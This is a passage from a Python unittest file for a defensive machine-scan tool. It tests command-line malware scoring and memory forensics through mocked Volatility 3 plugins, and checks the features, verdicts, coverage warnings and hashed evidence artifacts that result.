        self.assertEqual(cmdline["flags"], [])
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "cmdline_cim.json",
            "cmdline_scored.json",
            "scan_report.json",
        ])
        self.assert_report_consistent(result)
        self.assertIn("cmdline captured/unscored", result["summary"])

    def test_missing_database_still_records_processes_without_model(self):
        processes = [
            {"ProcessId": 100, "ParentProcessId": 4, "Name": "powershell.exe", "CommandLine": ENCODED_COMMAND}
        ]
        with mock.patch.object(machine_scan.shutil, "which", return_value="powershell.exe"), mock.patch.object(
            machine_scan.subprocess,
            "run",
            return_value=SimpleNamespace(returncode=0, stdout=json.dumps(processes).encode(), stderr=b""),
        ):
            result, _emitter, _ctx = self.run_scan(
                {"scan_cmdline": True}, db_path=self.workspace / "missing.db"
            )
        cmdline = result["cmdline"]
        self.assertTrue(cmdline["available"])
        self.assertIsNone(cmdline["verdict"])
        self.assertIsNone(cmdline["risk_score"])
        self.assertEqual(cmdline["processes_scanned"], 1)
        self.assertEqual(cmdline["processes_with_command_line"], 0)
        self.assertEqual(cmdline["processes_scored"], 0)
        self.assertEqual(cmdline["processes_without_command_line"], 0)
        self.assertEqual(cmdline["processes_not_scored"], 1)
        self.assertEqual(cmdline["unscored_breakdown"], {"model_unavailable": 1})
        self.assertEqual(cmdline["processes"][0]["verdict"], None)
        self.assertFalse(cmdline["processes"][0]["scored"])
        self.assertEqual(cmdline["processes"][0]["unscored_reason"], "model_unavailable")
        self.assertTrue(
            any("Workstation database is unavailable" in warning for warning in cmdline["warnings"])
        )
        self.assertIn("no command-line model scored this capture", cmdline["summary"])
        self.assertEqual(result["model_meta"], {})
        scored_disk = json.loads((Path(result["evidence_dir"]) / "cmdline_scored.json").read_text(encoding="utf-8"))
        self.assertEqual(scored_disk["warnings"], cmdline["warnings"])
        self.assertEqual(scored_disk["processes"], cmdline["processes"])
        self.assertEqual(result["artifacts"][0]["name"], "cmdline_cim.json")
        self.assert_report_consistent(result)

    def test_cmdline_scoring_uses_bundled_model_roots_for_appdata_workspace(self):
        with tempfile.TemporaryDirectory() as raw:
            root = Path(raw).resolve()
            workspace = root / "appdata"
            workspace.mkdir()
            bundled = root / "resources" / "models"
            bundled.mkdir(parents=True)
            model_name = "bundled_only_cmdline_model.json"
            bundled_model = bundled / model_name
            bundled_model.write_bytes(self.cmdline_model_path.read_bytes())
            digest = sha256_file(bundled_model)
            db_path = create_db(
                workspace / "workstation.db",
                models=[
                    {
                        "id": 1,
                        "engine": "cmdline",
                        "version": "cmdline-bundled-v1",
                        "path": f"backend/app/models/{model_name}",
                        "sha256": digest,
                        "validation_status": "validated_oof",
                    }
                ],
                registry=[{"model_id": 1, "engine": "cmdline", "role": "default"}],
            )
            processes = [
                {
                    "ProcessId": 100,
                    "ParentProcessId": 4,
                    "Name": "powershell.exe",
                    "CommandLine": ENCODED_COMMAND,
                }
            ]
            emitter = CaptureEmitter("bundled-models")
            ctx = make_ctx(
                workspace,
                kind="machine_scan",
                payload={"scan_cmdline": True},
                db_path=db_path,
                emitter=emitter,
                job_id="bundled-models",
                extra={"model_roots": [str(bundled)]},
            )
            with mock.patch.object(machine_scan.shutil, "which", return_value="powershell.exe"), mock.patch.object(
                machine_scan.subprocess,
                "run",
                return_value=SimpleNamespace(
                    returncode=0,
                    stdout=json.dumps(processes).encode(),
                    stderr=b"",
                ),
            ):
                result = run_machine_scan(ctx)
        cmdline = result["cmdline"]
        self.assertTrue(cmdline["available"])
        self.assertEqual(cmdline["model"]["version"], "cmdline-bundled-v1")
        self.assertEqual(cmdline["warnings"], [])
        self.assertEqual(cmdline["processes_scanned"], 1)
        self.assertIn(
            cmdline["processes"][0]["verdict"],
            ("MALICIOUS", "SUSPICIOUS", "BENIGN"),
        )
        self.assertEqual(result["model_meta"], {"cmdline": "cmdline-bundled-v1"})


class MemoryScanTests(MachineScanFixture):
    @staticmethod
    def _probe_patch(plugins=None):
        return mock.patch.object(
            machine_scan,
            "_volatility_probe",
            return_value=(
                "Volatility 3 Framework 2.28.2",
                list(plugins if plugins is not None else ALL_CURATED_WINDOWS_PLUGINS),
            ),
        )

    def test_mocked_volatility_info_pslist_malfind_and_scoring(self):
        dump = self.workspace / "dumps" / "memory.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        info = [{"Variable": "Kernel Base", "Value": "0xf8000000"}]
        pslist = [
            {"PID": 4, "PPID": 0, "Threads": 10, "Handles": 50},
            {"PID": 100, "PPID": 4, "Threads": 15, "Handles": 80},
            {"PID": 200, "PPID": 4, "Threads": 20, "Handles": 100},
        ]
        malfind = [
            {"PID": 100, "CommitCharge": 4096, "Protection": "PAGE_EXECUTE_READWRITE"},
            {"PID": 100, "CommitCharge": 2048, "Protection": "PAGE_EXECUTE_READ"},
            {"PID": 300, "CommitCharge": 1024, "Protection": "PAGE_EXECUTE_READWRITE"},
        ]
        vol_path = "C:/tools/vol.exe"
        fake = FakeVolatilityPopen(
            plugin_responder({
                "windows.info": json.dumps(info).encode("utf-8"),
                "windows.pslist": json.dumps(pslist).encode("utf-8"),
                "windows.malfind": "\n".join(json.dumps(row) for row in malfind).encode("utf-8"),
            })
        )

        with mock.patch.object(machine_scan, "_volatility_binary", return_value=(vol_path, [])) as resolver, self._probe_patch(), mock.patch.object(
            machine_scan.subprocess, "Popen", side_effect=fake
        ):
            result, emitter, _ctx = self.run_scan(
                {
                    "memory_dump_path": "dumps/memory.raw",
                    "volatility_path": r"C:\Custom\vol.exe",
                },
                job_id="machine-memory",
            )
        resolver.assert_called_once_with(r"C:\Custom\vol.exe")

        dump_resolved = dump.resolve()
        self.assertEqual(
            [process.command for process in fake.instances],
            [
                [vol_path, "-f", str(dump_resolved), "-r", "json", "windows.info"],
                [vol_path, "-f", str(dump_resolved), "-r", "json", "windows.pslist"],
                [vol_path, "-f", str(dump_resolved), "-r", "json", "windows.malfind"],
            ],
        )
        evidence_dir = Path(result["evidence_dir"])
        expected_features = {
            "pslist.nproc": 3.0,
            "pslist.nppid": 2.0,
            "pslist.avg_threads": 15.0,
            "pslist.avg_handlers": 230.0 / 3.0,
            "handles.nhandles": 230.0,
            "handles.avg_handles_per_proc": 230.0 / 3.0,
            "malfind.ninjections": 3.0,
            "malfind.commitCharge": 7168.0,
            "malfind.protection": 2.0,
            "malfind.uniqueInjections": 2.0,
        }
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertTrue(memory["requested"])
        self.assertIsNone(memory["reason"])
        self.assertEqual(memory["memory_profile"], "fast")
        self.assertEqual(memory["feature_schema"], MEMORY_PARTIAL_SCHEMA)
        self.assertEqual(memory["feature_names"], MEMORY_PARTIAL_FEATURES)
        self.assertEqual(set(memory["features"]), set(MEMORY_PARTIAL_FEATURES))
        for name, expected in expected_features.items():
            self.assertAlmostEqual(memory["features"][name], expected, places=6, msg=name)
        self.assertEqual(memory["processes_scanned"], 3)
        self.assertEqual(memory["malfind_regions"], 3)
        self.assertEqual(memory["injected_processes"], 2)
        self.assertEqual(memory["memory_dump_path"], str(dump_resolved))
        self.assertEqual(
            memory["volatility_plugins"],
            ["windows.info", "windows.pslist", "windows.malfind"],
        )
        self.assertEqual(
            memory["feature_plugins"], ["windows.pslist", "windows.malfind"]
        )
        self.assertEqual(memory["volatility_version"], "Volatility 3 Framework 2.28.2")
        self.assertEqual(memory["feature_completeness"], 1.0)
        self.assertEqual(memory["thresholds"], THRESHOLD_RECORD)
        self.assertEqual(memory["model"]["version"], "memory-test-partial")
        self.assertEqual(memory["warnings"], [])
        self.assertTrue(memory["corroborated"])
        self.assertEqual(memory["corroboration_reasons"], ["malfind injections=3"])
        self.assertEqual(memory["verdict"], verdict_for(memory["risk_score"])[0])
        self.assertEqual(memory["threat_level"], verdict_for(memory["risk_score"])[1])
        self.assertEqual(memory["probability"], round(memory["probability"], 4))
        self.assertIn("Parsed 3 process(es) and 3 malfind region(s) (2 injected PID(s))", memory["summary"])
        self.assertIn(f"score {memory['risk_score']:.2f}", memory["summary"])
        flag_labels = {flag["label"]: flag for flag in memory["flags"]}
        self.assertIn("malfind injected regions", flag_labels)
        self.assertEqual(flag_labels["malfind injected regions"]["count"], 3)
        self.assertEqual(flag_labels["malfind injected regions"]["severity"], "strong")
        self.assertEqual(memory["evidence"]["malfind_injections"], 3.0)
        self.assertEqual(memory["evidence"]["feature_count"], 10)
        self.assertEqual(memory["evidence"]["clamped_features"], [])
        self.assertEqual(memory["evidence"]["model_features"], memory["features"])
        self.assertEqual(result["model_meta"], {"memory": "memory-test-partial"})

        statuses = {item["name"]: item for item in memory["plugin_statuses"]}
        self.assertEqual(list(statuses), ["windows.info", "windows.pslist", "windows.malfind"])
        for name, rows in (("windows.info", 1), ("windows.pslist", 3), ("windows.malfind", 3)):
            self.assertEqual(statuses[name]["status"], "success")
            self.assertTrue(statuses[name]["required"])
            self.assertEqual(statuses[name]["rows"], rows)
            self.assertIsNone(statuses[name]["error"])
            self.assertGreaterEqual(statuses[name]["elapsed_seconds"], 0.0)
        coverage = memory["coverage"]
        self.assertEqual(coverage["profile"], "fast")
        self.assertEqual(
            coverage["required_plugins"],
            ["windows.info", "windows.pslist", "windows.malfind"],
        )
        self.assertEqual(coverage["completed_required_plugins"], coverage["required_plugins"])
        self.assertEqual(coverage["optional_plugins_requested"], [])
        self.assertEqual(coverage["completed_optional_plugins"], [])
        self.assertEqual(coverage["skipped_optional_plugins"], [])
        self.assertEqual(coverage["plugin_completeness"], 1.0)
        self.assertEqual(coverage["model_feature_completeness"], 1.0)
        self.assertEqual(coverage["catalog_discovered_count"], len(ALL_CURATED_WINDOWS_PLUGINS))
        self.assertEqual(memory["memory_catalog"], {
            "discovered_count": len(ALL_CURATED_WINDOWS_PLUGINS),
            "catalog_parsed": True,
        })
        self.assertIsNone(memory["netscan_features"])
        self.assertEqual(memory["optional_plugins_requested"], [])
        self.assertEqual(memory["optional_plugins_completed"], [])
        self.assertEqual(memory["optional_plugins_skipped"], [])

        info_disk = json.loads((evidence_dir / "memory_info.vol.json").read_text(encoding="utf-8"))
        self.assertEqual(info_disk, {"plugin": "windows.info", "rows": info})
        pslist_disk = json.loads((evidence_dir / "memory_pslist.vol.json").read_text(encoding="utf-8"))
        self.assertEqual(pslist_disk, {"plugin": "windows.pslist", "rows": pslist})
        malfind_disk = json.loads((evidence_dir / "memory_malfind.vol.json").read_text(encoding="utf-8"))
        self.assertEqual(malfind_disk, {"plugin": "windows.malfind", "rows": malfind})
        features_disk = json.loads((evidence_dir / "memory_features.json").read_text(encoding="utf-8"))
        self.assertEqual(features_disk["schema"], MEMORY_PARTIAL_SCHEMA)
        self.assertEqual(features_disk["memory_profile"], "fast")
        self.assertEqual(features_disk["processes_scanned"], 3)
        self.assertEqual(features_disk["malfind_regions"], 3)
        self.assertEqual(features_disk["feature_names"], MEMORY_PARTIAL_FEATURES)
        self.assertEqual(features_disk["coverage"], coverage)
        self.assertEqual(len(features_disk["plugin_statuses"]), 3)
        for name in MEMORY_PARTIAL_FEATURES:
            self.assertAlmostEqual(features_disk["features"][name], expected_features[name], places=6)
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "memory_info.vol.json",
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        kinds = {item["name"]: (item["kind"], item["engine"]) for item in result["artifacts"]}
        self.assertEqual(kinds["memory_info.vol.json"], ("volatility", "memory"))
        self.assertEqual(kinds["memory_pslist.vol.json"], ("volatility", "memory"))
        self.assertEqual(kinds["memory_malfind.vol.json"], ("volatility", "memory"))
        self.assertEqual(kinds["memory_features.json"], ("features", "memory"))
        artifact_hashes = {item["name"]: item["sha256"] for item in result["artifacts"]}
        for name in ("windows.info", "windows.pslist", "windows.malfind"):
            status = statuses[name]
            self.assertEqual(status["sha256"], artifact_hashes[status["artifact"]])
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)
        self.assertEqual(result["unavailable_sources"], [])
        expected_combined = combine_engine_results({
            "memory": {
                "available": True,
                "verdict": memory["verdict"],
                "risk_score": memory["risk_score"],
                "corroborated": memory["corroborated"],
                "corroboration_reasons": memory["corroboration_reasons"],
            }
        })
        self.assertEqual(result["combined"]["verdict"], expected_combined["verdict"])
        self.assertEqual(result["combined"]["threat_level"], expected_combined["threat_level"])
        self.assertEqual(result["combined"]["risk_score"], expected_combined["risk_score"])
        self.assertIn("memory", result["summary"])
        self.assertTrue(all(event["job_id"] == "machine-memory" for event in emitter.events))

    def test_full_memory_profile_produces_49_features_and_scores(self):
        dump = self.workspace / "dumps" / "full.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        info = [{"Variable": "Kernel Base", "Value": "0xf8000000"}]
        rows: dict[str, list[dict]] = {
            "windows.info": info,
            "windows.pslist": [
                {"PID": 4, "PPID": 0, "Threads": 4, "Handles": 10, "Wow64": False},
                {"PID": 100, "PPID": 4, "Threads": 8, "Handles": 20, "Wow64": True},
            ],
            "windows.dlllist": [
                {"PID": 4, "Name": "ntdll.dll"},
                {"PID": 4, "Name": "kernel32.dll"},
                {"PID": 100, "Name": "ntdll.dll"},
            ],
            "windows.handles": [
                {"PID": 4, "Type": "File"},
                {"PID": 4, "Type": "File"},
                {"PID": 100, "Type": "Mutant"},
                {"PID": 100, "Type": "Event"},
                {"PID": 100, "Type": "Thread"},
                {"PID": 100, "Type": "Key"},
                {"PID": 100, "Type": "ALPC Port"},
                {"PID": 100, "Type": "Section"},
                {"PID": 100, "Type": "Directory"},
            ],
            "windows.ldrmodules": [
                {"PID": 4, "InLoad": True, "InInit": True, "InMem": False},
                {"PID": 100, "InLoad": False, "InInit": False, "InMem": True},
            ],
            "windows.malfind": [
                {"PID": 100, "CommitCharge": 2048, "Protection": "PAGE_EXECUTE_READWRITE"},
                {"PID": 100, "CommitCharge": 1024, "Protection": "PAGE_EXECUTE_READ"},
            ],
            "windows.psxview": [
                {"PID": 4, "pslist": True, "psscan": True, "thrdscan": True, "csrss": True},
                {"PID": 100, "pslist": True, "psscan": False, "thrdscan": False, "csrss": False},
            ],
            "windows.modules": [{"Name": name} for name in ("ntoskrnl", "hal", "win32k", "tcpip", "ntfs")],
            "windows.svcscan": [
                {"Type": "SERVICE_KERNEL_DRIVER", "State": "SERVICE_RUNNING"},
                {"Type": "SERVICE_FILE_SYSTEM_DRIVER", "State": "SERVICE_STOPPED"},
                {"Type": "SERVICE_WIN32_OWN_PROCESS", "State": "SERVICE_RUNNING"},
                {"Type": "SERVICE_WIN32_SHARE_PROCESS", "State": "SERVICE_RUNNING"},
                {"Type": "SERVICE_WIN32_OWN_PROCESS | SERVICE_INTERACTIVE_PROCESS", "State": "SERVICE_STOPPED"},
            ],
            "windows.callbacks": [
                {"Module": "ntoskrnl.exe", "Type": "GenericKernelCallback"},
                {"Module": None, "Type": "ObjectCallback"},
            ],
        }
        full_plugins = [
            "windows.info", "windows.pslist", "windows.malfind", "windows.dlllist",
            "windows.handles", "windows.ldrmodules", "windows.psxview", "windows.modules",
            "windows.svcscan", "windows.callbacks",
        ]
        fake = FakeVolatilityPopen(
            plugin_responder({
                plugin: json.dumps(rows[plugin]).encode("utf-8") for plugin in full_plugins
            })
        )
        with tempfile.TemporaryDirectory() as raw:
            root = Path(raw)
            full_model_path = train_synthetic_model(
                root / "memory_full_model.json", MEMORY_FULL_FEATURES
            )
            full_db = create_db(
                root / "full.db",
                models=[model_row(
                    40,
                    "memory",
                    full_model_path,
                    version="memory-test-full",
                    validation_status="validated_oof",
                )],
                registry=[{"model_id": 40, "engine": "memory", "role": "default"}],
            )
            with mock.patch.object(
                machine_scan, "_volatility_binary", return_value=("vol.exe", [])
            ), self._probe_patch(), mock.patch.object(
                machine_scan.subprocess, "Popen", side_effect=fake
            ):
                result, _emitter, _ctx = self.run_scan(
                    {
                        "memory_dump_path": str(dump),
                        "memory_profile": "full",
                        "memory_timeout_seconds": 900,
                    },
                    db_path=full_db,
                    job_id="machine-memory-full",
                )

        self.assertEqual([process.command[-1] for process in fake.instances], full_plugins)
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertEqual(memory["memory_profile"], "full")
        self.assertEqual(memory["feature_schema"], MEMORY_FULL_SCHEMA)
        self.assertEqual(memory["feature_names"], MEMORY_FULL_FEATURES)
        self.assertEqual(len(memory["features"]), 49)
        self.assertEqual(list(memory["features"]), MEMORY_FULL_FEATURES)
        self.assertEqual(memory["volatility_plugins"], full_plugins)
        self.assertEqual(memory["feature_plugins"], full_plugins[1:])
        self.assertEqual(memory["feature_completeness"], 1.0)
        self.assertEqual(memory["warnings"], [])
        self.assertEqual(memory["model"]["version"], "memory-test-full")
        self.assertEqual(result["model_meta"], {"memory": "memory-test-full"})
        self.assertIsNotNone(memory["verdict"])
        self.assertIsNotNone(memory["risk_score"])
        self.assertEqual(memory["evidence"]["feature_count"], 49)
        self.assertEqual(memory["evidence"]["clamped_features"], [])
        features = memory["features"]
        self.assertEqual(features["pslist.nproc"], 2.0)
        self.assertEqual(features["pslist.nprocs64bit"], 1.0)
        self.assertEqual(features["pslist.avg_threads"], 6.0)
        self.assertEqual(features["pslist.avg_handlers"], 15.0)
        self.assertEqual(features["dlllist.ndlls"], 3.0)
        self.assertEqual(features["dlllist.avg_dlls_per_proc"], 1.5)
        self.assertEqual(features["handles.nhandles"], 9.0)
        self.assertEqual(features["handles.avg_handles_per_proc"], 4.5)
        self.assertEqual(features["handles.nfile"], 2.0)
        self.assertEqual(features["handles.nport"], 1.0)
        self.assertEqual(features["handles.nmutant"], 1.0)
        self.assertEqual(features["ldrmodules.not_in_load"], 1.0)
        self.assertEqual(features["ldrmodules.not_in_mem_avg"], 0.5)
        self.assertEqual(features["malfind.ninjections"], 2.0)
        self.assertEqual(features["malfind.commitCharge"], 3072.0)
        self.assertEqual(features["malfind.protection"], 1.0)
        self.assertEqual(features["malfind.uniqueInjections"], 1.0)
        self.assertEqual(features["psxview.not_in_pslist"], 0.0)
        self.assertEqual(features["psxview.not_in_eprocess_pool"], 1.0)
        self.assertEqual(features["psxview.not_in_ethread_pool_false_avg"], 0.5)
        self.assertEqual(features["psxview.not_in_csrss_handles"], 1.0)
        self.assertEqual(features["modules.nmodules"], 5.0)
        self.assertEqual(features["svcscan.nservices"], 5.0)
        self.assertEqual(features["svcscan.kernel_drivers"], 1.0)
        self.assertEqual(features["svcscan.fs_drivers"], 1.0)
        self.assertEqual(features["svcscan.process_services"], 2.0)
        self.assertEqual(features["svcscan.shared_process_services"], 1.0)
        self.assertEqual(features["svcscan.interactive_process_services"], 1.0)
        self.assertEqual(features["svcscan.nactive"], 3.0)
        self.assertEqual(features["callbacks.ncallbacks"], 2.0)
        self.assertEqual(features["callbacks.nanonymous"], 1.0)
        self.assertEqual(features["callbacks.ngeneric"], 1.0)
        statuses = memory["plugin_statuses"]
        self.assertEqual(len(statuses), 10)
        self.assertTrue(all(item["status"] == "success" for item in statuses))
        self.assertEqual(len(memory["coverage"]["completed_required_plugins"]), 10)
        self.assertEqual(memory["coverage"]["plugin_completeness"], 1.0)
        artifact_names = [item["name"] for item in result["artifacts"]]
        self.assertEqual(artifact_names, [
            "memory_info.vol.json",
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_dlllist.vol.json",
            "memory_handles.vol.json",
            "memory_ldrmodules.vol.json",
            "memory_psxview.vol.json",
            "memory_modules.vol.json",
            "memory_svcscan.vol.json",
            "memory_callbacks.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)

    def test_optional_deep_plugins_report_unavailable_and_netscan_features(self):
        dump = self.workspace / "dumps" / "optional.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        pslist = [
            {"PID": 4, "PPID": 0, "Threads": 2, "Handles": 4},
            {"PID": 100, "PPID": 4, "Threads": 5, "Handles": 10},
            {"PID": 200, "PPID": 4, "Threads": 8, "Handles": 16},
        ]
        info = [{"Variable": "Kernel Base", "Value": "0xf8000000"}]
        psscan = [{"PID": 4}, {"PID": 100}, {"PID": 200}]
        netscan = [
            {"Proto": "TCP", "State": "ESTABLISHED", "ForeignPort": 4444, "PID": 100},
            {"Proto": "TCPv4", "State": "LISTEN", "ForeignPort": 0, "PID": 4},
            {"Proto": "UDPv6", "State": "", "ForeignPort": 53, "PID": 200},
        ]
        probe_plugins = [
            "windows.info", "windows.pslist", "windows.malfind",
            "windows.psscan", "windows.netscan",
        ]
        fake = FakeVolatilityPopen(
            plugin_responder({
                "windows.info": json.dumps(info).encode(),
                "windows.pslist": json.dumps(pslist).encode(),
                "windows.malfind": b"[]",
                "windows.psscan": json.dumps(psscan).encode(),
                "windows.netscan": json.dumps(netscan).encode(),
            })
        )
        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(probe_plugins), mock.patch.object(
            machine_scan.subprocess, "Popen", side_effect=fake
        ):
            result, _emitter, _ctx = self.run_scan(
                {
                    "memory_dump_path": str(dump),
                    "memory_profile": "fast",
                    "memory_optional_plugins": [
                        "windows.psscan",
                        "windows.netscan",
                        "windows.cmdline",
                        "windows.psscan",
                    ],
                }
            )
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertEqual(memory["feature_schema"], MEMORY_PARTIAL_SCHEMA)
        self.assertEqual(len(memory["features"]), 10)
        self.assertEqual(memory["model"]["version"], "memory-test-partial")
        self.assertEqual(
            [process.command[-1] for process in fake.instances],
            ["windows.info", "windows.pslist", "windows.malfind", "windows.psscan", "windows.netscan"],
        )
        self.assertEqual(
            memory["optional_plugins_requested"],
            ["windows.psscan", "windows.netscan", "windows.cmdline"],
        )
        self.assertEqual(memory["optional_plugins_completed"], ["windows.psscan", "windows.netscan"])
        self.assertEqual(memory["optional_plugins_skipped"], ["windows.cmdline"])
        statuses = {item["name"]: item for item in memory["plugin_statuses"]}
        self.assertEqual(statuses["windows.psscan"]["status"], "success")
        self.assertFalse(statuses["windows.psscan"]["required"])
        self.assertEqual(statuses["windows.netscan"]["status"], "success")
        self.assertEqual(statuses["windows.cmdline"]["status"], "unavailable")
        self.assertFalse(statuses["windows.cmdline"]["required"])
        self.assertIn("not listed", statuses["windows.cmdline"]["error"])
        netscan_features = memory["netscan_features"]
        self.assertEqual(netscan_features, {
            "netscan.nconns": 3.0,
            "netscan.nconns_tcp": 2.0,
            "netscan.nconns_udp": 1.0,
            "netscan.nconns_listening": 1.0,
            "netscan.nconns_established": 1.0,
            "netscan.unique_remote_ports": 3.0,
            "netscan.suspicious_ports": 1.0,
            "netscan.avg_conns_per_proc": 1.0,
        })
        self.assertNotIn("netscan.nconns", memory["features"])
        joined_warnings = " ".join(memory["warnings"])
        self.assertIn("Optional memory plugin windows.cmdline is not available", joined_warnings)
        self.assertIn("windows.netscan produced informative network features", joined_warnings)
        self.assertIn("Memory coverage is incomplete", joined_warnings)
        self.assertIn("windows.cmdline", joined_warnings)
        coverage = memory["coverage"]
        self.assertEqual(coverage["optional_plugins_requested"], memory["optional_plugins_requested"])
        self.assertEqual(coverage["completed_optional_plugins"], ["windows.psscan", "windows.netscan"])
        self.assertEqual(coverage["skipped_optional_plugins"], ["windows.cmdline"])
        self.assertEqual(coverage["plugin_completeness"], round(5 / 6, 4))
        self.assertEqual(coverage["model_feature_completeness"], 1.0)
        features_disk = json.loads(
            (Path(result["evidence_dir"]) / "memory_features.json").read_text(encoding="utf-8")
        )
        self.assertEqual(features_disk["netscan_features"], netscan_features)
        self.assertIn("Informative only", features_disk["netscan_note"])
        self.assertEqual(features_disk["schema"], MEMORY_PARTIAL_SCHEMA)
        artifact_names = [item["name"] for item in result["artifacts"]]
        self.assertIn("memory_psscan.vol.json", artifact_names)
        self.assertIn("memory_netscan.vol.json", artifact_names)
        self.assertNotIn("memory_cmdline.vol.json", artifact_names)
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)

    def test_optional_plugin_failure_continues_with_explicit_coverage_warning(self):
        dump = self.workspace / "dumps" / "optional-fail.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        pslist = [{"PID": 4, "PPID": 0, "Threads": 2, "Handles": 4}]
        probe_plugins = [
            "windows.info", "windows.pslist", "windows.malfind", "windows.psscan"
        ]
        fake = FakeVolatilityPopen(
            plugin_responder({
                "windows.info": json.dumps([{"Variable": "Kernel", "Value": "x"}]).encode(),
                "windows.pslist": json.dumps(pslist).encode(),
                "windows.malfind": b"[]",
                "windows.psscan": (b"", b"psscan exploded", 2),
            })
        )
        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(probe_plugins), mock.patch.object(
            machine_scan.subprocess, "Popen", side_effect=fake
        ):
            result, _emitter, _ctx = self.run_scan(
                {
                    "memory_dump_path": str(dump),
                    "memory_optional_plugins": ["windows.psscan"],
                }
            )
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertEqual(memory["model"]["version"], "memory-test-partial")
        self.assertEqual(memory["optional_plugins_completed"], [])
        self.assertEqual(memory["optional_plugins_skipped"], ["windows.psscan"])
        statuses = {item["name"]: item for item in memory["plugin_statuses"]}
        self.assertEqual(statuses["windows.psscan"]["status"], "failed")
        self.assertIn("psscan exploded", statuses["windows.psscan"]["error"])
        self.assertIsNone(statuses["windows.psscan"]["artifact"])
        joined_warnings = " ".join(memory["warnings"])
        self.assertIn("Optional memory plugin windows.psscan failed", joined_warnings)
        self.assertIn("Memory coverage is incomplete", joined_warnings)
        self.assertEqual(memory["coverage"]["plugin_completeness"], 0.75)
        self.assertEqual(memory["coverage"]["model_feature_completeness"], 1.0)
        artifact_names = [item["name"] for item in result["artifacts"]]
        self.assertNotIn("memory_psscan.vol.json", artifact_names)
        self.assertEqual(artifact_names, [
            "memory_info.vol.json",
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)

    def test_required_plugin_failures_report_exact_plugin_and_keep_prior_artifacts(self):
        dump = self.workspace / "dumps" / "failure.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"BROKEN")
        info_ok = json.dumps([{"Variable": "Kernel Base", "Value": "0xf800"}]).encode()
        pslist_ok = json.dumps([{"PID": 4, "PPID": 0, "Threads": 2, "Handles": 4}]).encode()

        scenarios = [
            {
                "label": "info exits nonzero",
                "responses": {"windows.info": (b"", b"Invalid memory image", 1)},
                "plugin": "windows.info",
                "expected": "Invalid memory image",
                "artifacts": ["scan_report.json"],
                "succeeded_before": [],
            },
            {
                "label": "info empty",
                "responses": {"windows.info": b"[]"},
                "plugin": "windows.info",
                "expected": "returned no kernel information",
                "artifacts": ["scan_report.json"],
                "succeeded_before": [],
            },
            {
                "label": "pslist exits nonzero",
                "responses": {
                    "windows.info": info_ok,
                    "windows.pslist": (b"", b"Invalid memory image", 1),
                },
                "plugin": "windows.pslist",
                "expected": "Invalid memory image",
                "artifacts": ["memory_info.vol.json", "scan_report.json"],
                "succeeded_before": ["windows.info"],
            },
            {
                "label": "pslist empty",
                "responses": {"windows.info": info_ok, "windows.pslist": b"[]"},
                "plugin": "windows.pslist",
                "expected": "returned no processes",
                "artifacts": ["memory_info.vol.json", "scan_report.json"],
                "succeeded_before": ["windows.info"],
            },
            {
                "label": "malfind fails",
                "responses": {
                    "windows.info": info_ok,
                    "windows.pslist": pslist_ok,
                    "windows.malfind": (b"", b"malfind crashed", 2),
                },
                "plugin": "windows.malfind",
                "expected": "malfind crashed",
                "artifacts": [
                    "memory_info.vol.json",
                    "memory_pslist.vol.json",
                    "scan_report.json",
                ],
                "succeeded_before": ["windows.info", "windows.pslist"],
            },
        ]
        for scenario in scenarios:
            with self.subTest(label=scenario["label"]):
                fake = FakeVolatilityPopen(plugin_responder(scenario["responses"]))
                with mock.patch.object(
                    machine_scan, "_volatility_binary", return_value=("vol.exe", [])
                ), self._probe_patch(), mock.patch.object(
                    machine_scan.subprocess, "Popen", side_effect=fake
                ):
                    result, _emitter, _ctx = self.run_scan({"memory_dump_path": str(dump)})
                memory = result["memory"]
                self.assertFalse(memory["available"])
                self.assertTrue(memory["requested"])
                plugin = scenario["plugin"]
                self.assertIn(f"Volatility {plugin} failed on the provided image", memory["reason"])
                self.assertIn(scenario["expected"], memory["reason"])
                if scenario["expected"] in {"returned no kernel information", "returned no processes"}:
                    self.assertIn("the image could not be scored", memory["reason"])
                self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
                self.assertEqual(memory["memory_profile"], "fast")
                self.assertEqual(memory["volatility_plugins"], scenario["succeeded_before"])
                statuses = memory["plugin_statuses"]
                failed = statuses[-1]
                self.assertEqual(failed["name"], plugin)
                self.assertEqual(failed["status"], "failed")
                self.assertTrue(failed["required"])
                self.assertIn(scenario["expected"], failed["error"])
                self.assertEqual(
                    [item["name"] for item in statuses[:-1]],
                    scenario["succeeded_before"],
                )
                self.assertEqual(
                    [item["name"] for item in statuses if item["status"] == "success"],
                    scenario["succeeded_before"],
                )
                evidence_dir = Path(result["evidence_dir"])
                self.assertEqual(
                    sorted(path.name for path in evidence_dir.iterdir()),
                    sorted(scenario["artifacts"]),
                )
                self.assertEqual(
                    [item["name"] for item in result["artifacts"]],
                    scenario["artifacts"],
                )
                self.assertNotIn("memory_features.json", scenario["artifacts"])
                self.assertIsNone(result["combined"]["verdict"])
                self.assert_all_artifacts_hashed(result)
                self.assert_report_consistent(result)

    def test_missing_required_plugin_is_reported_before_running_image(self):
